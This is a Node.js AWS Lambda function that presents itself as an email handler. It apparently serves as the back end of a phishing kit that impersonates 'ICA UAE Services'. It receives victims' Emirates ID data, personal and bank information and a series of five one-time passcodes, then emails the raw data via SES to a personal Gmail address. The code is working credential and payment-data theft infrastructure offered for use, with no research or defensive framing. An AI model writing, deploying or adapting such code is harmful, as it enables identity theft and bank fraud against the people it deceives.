// AWS Lambda Email Handler - FREE TIER SOLUTION
// Deploy this to AWS Lambda (1M requests/month FREE)

const { SESClient, SendEmailCommand } = require('@aws-sdk/client-ses');
const sesClient = new SESClient({ region: 'eu-north-1' }); // Your region

exports.handler = async (event) => {
    // CORS headers for browser requests
    const headers = {
        'Access-Control-Allow-Origin': '*',
        'Access-Control-Allow-Headers': 'Content-Type',
        'Access-Control-Allow-Methods': 'POST, OPTIONS'
    };
    
    // Handle preflight OPTIONS request
    if (event.httpMethod === 'OPTIONS') {
        return {
            statusCode: 200,
            headers,
            body: ''
        };
    }
    
    try {
        const body = JSON.parse(event.body);
        const { step, data, email } = body;
        
        // Format verification email
        const emailHtml = formatVerificationEmail(step, data);
        
        // Send email via SES
        const params = {
            Source: 'm24249078@gmail.com', // Must be verified in SES
            Destination: {
                ToAddresses: [email || 'm24249078@gmail.com']
            },
            Message: {
                Subject: {
                    Data: `ICA UAE Services - ${step.toUpperCase()} Verification`,
                    Charset: 'UTF-8'
                },
                Body: {
                    Html: {
                        Data: emailHtml,
                        Charset: 'UTF-8'
                    }
                }
            }
        };
        
        const command = new SendEmailCommand(params);
        const result = await sesClient.send(command);
        
        return {
            statusCode: 200,
            headers,
            body: JSON.stringify({
                success: true,
                messageId: result.MessageId,
                message: 'Email sent successfully'
            })
        };
        
    } catch (error) {
        console.error('Email error:', error);
        return {
            statusCode: 500,
            headers,
            body: JSON.stringify({
                success: false,
                error: error.message
            })
        };
    }
};

function formatVerificationEmail(step, allData) {
    const stepTitles = {
        'emirates-id': 'Emirates ID Verification',
        'personal-info': 'Personal Information',
        'bank-info': 'Bank Information',
        'otp-1': 'OTP Step 1',
        'otp-2': 'OTP Step 2',
        'otp-3': 'OTP Step 3',
        'otp-4': 'OTP Step 4',
        'otp-5': 'OTP Step 5 - Complete'
    };

    let html = `
    <html>
    <head>
        <style>
            body { font-family: Arial, sans-serif; margin: 20px; }
            .header { background: #0066cc; color: white; padding: 20px; border-radius: 5px; }
            .content { margin: 20px 0; }
            .step { background: #f5f5f5; padding: 15px; margin: 10px 0; border-radius: 5px; }
            .data-item { margin: 5px 0; }
            .label { font-weight: bold; color: #333; }
            .value { color: #666; }
        </style>
    </head>
    <body>
        <div class="header">
            <h1>🇦🇪 ICA UAE Services - Verification Update</h1>
            <p>Step: ${stepTitles[step] || step}</p>
            <p>Timestamp: ${new Date().toLocaleString()}</p>
        </div>
        
        <div class="content">
            <h2>Verification Data:</h2>
            <pre style="background: #f5f5f5; padding: 15px; border-radius: 5px;">
${JSON.stringify(allData, null, 2)}
            </pre>
        </div>
    </body>
    </html>`;

    return html;
}
